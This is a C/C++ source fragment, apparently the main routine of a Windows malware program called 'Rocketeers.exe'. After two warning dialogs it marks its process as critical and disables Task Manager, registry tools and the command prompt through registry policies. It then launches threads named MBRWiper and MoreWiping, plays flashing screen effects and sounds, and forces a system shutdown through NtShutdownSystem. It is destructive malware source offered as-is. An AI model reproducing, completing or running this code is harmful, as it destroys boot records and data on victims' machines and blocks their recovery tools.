	if (MessageBoxW(NULL, L"Run noskid Malware?\nWarning!\nThis deletes physical drives, contains strong language, loud noises and flashing colors. The creator is not responsible.", L"Rocketeers.exe by Underwater Tiny Kong & MalvareKing (noskid)", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
	{
		ExitProcess(0);
	}
	else
	{
		if (MessageBoxW(NULL, L"Really?\nthis deletes physical drives and Windows.", L"Rocketeers.exe by Underwater Tiny Kong & MalvareKing (noskid)", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
		{
			ExitProcess(0);
		}
		else
		{
			ProcessIsCritical();
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", REG_DWORD, 1);
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableRegistryTools", REG_DWORD, 1);
			reg_add(HKEY_CURRENT_USER, L"SOFTWARE\\Policies\\Microsoft\\Windows\\System", L"DisableCMD", REG_DWORD, 2);
			CreateThread(0, 0, MBRWiper, 0, 0, 0);
			Sleep(2500);
			HANDLE thread1 = CreateThread(0, 0, shader1, 0, 0, 0);
			HANDLE thread1point1 = CreateThread(0, 0, mamap, 0, 0, 0);
			sound1();
			Sleep(30000);
			TerminateThread(thread1, 0);
			CloseHandle(thread1);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread2 = CreateThread(0, 0, shader2, 0, 0, 0);
			//HANDLE thread1point1 = CreateThread(0, 0, mamap, 0, 0, 0);
			sound2();
			Sleep(30000);
			TerminateThread(thread2, 0);
			CloseHandle(thread2);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread3 = CreateThread(0, 0, shader3, 0, 0, 0);
			HANDLE thread3point1 = CreateThread(0, 0, mamap2, 0, 0, 0);
			sound3();
			Sleep(30000);
			TerminateThread(thread3, 0);
			CloseHandle(thread3);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread4 = CreateThread(0, 0, shader4, 0, 0, 0);
			//HANDLE thread1point1 = CreateThread(0, 0, mamap, 0, 0, 0);
			sound4();
			Sleep(30000);
			TerminateThread(thread4, 0);
			CloseHandle(thread4);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread5 = CreateThread(0, 0, shader5, 0, 0, 0);
			//HANDLE thread1point1 = CreateThread(0, 0, mamap, 0, 0, 0);
			sound5();
			Sleep(30000);
			TerminateThread(thread5, 0);
			CloseHandle(thread5);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			CreateThread(0, 0, opener, 0, 0, 0);
			CreateThread(0, 0, MoreWiping, 0, 0, 0);
			HANDLE thread6 = CreateThread(0, 0, shader6, 0, 0, 0);
			//HANDLE thread1point1 = CreateThread(0, 0, mamap, 0, 0, 0);
			sound6();
			Sleep(30000);
			TerminateThread(thread6, 0);
			CloseHandle(thread6);
			InvalidateRect(0, 0, 0);
			Sleep(100);
			HANDLE thread7 = CreateThread(0, 0, shader7, 0, 0, 0);
			HANDLE thread7point1 = CreateThread(0, 0, mamap3, 0, 0, 0);
			sound7();
			Sleep(30000);
			TerminateThread(thread7, 0);
			CloseHandle(thread7);
			TerminateThread(thread7point1, 0);
			CloseHandle(thread7point1);
			TerminateThread(thread3point1, 0);
			CloseHandle(thread3point1);
			TerminateThread(thread1point1, 0);
			CloseHandle(thread1point1);
			InvalidateRect(0, 0, 0);
			Sleep(100);

			HMODULE hNtdll = LoadLibraryW(L"ntdll.dll");
			if (!hNtdll) {
				return 0x01;
			}

			RtlAdjustPrivilege pRtlAdjustPrivilege = (RtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
			NtShutdownSystem pNtShutdownSystem = (NtShutdownSystem)GetProcAddress(hNtdll, "NtShutdownSystem");

			if (!pRtlAdjustPrivilege || !pNtShutdownSystem) {
				FreeLibrary(hNtdll);
				return 0x01;
			}

			BOOLEAN previousValue;
			NTSTATUS status = pRtlAdjustPrivilege(19 /* SeShutdownPrivilege */, TRUE, FALSE, &previousValue);

			if (status == 0) {
				NtShutdownSystem(1);
			}

			FreeLibrary(hNtdll);
			return 0x00;
		}
	}
}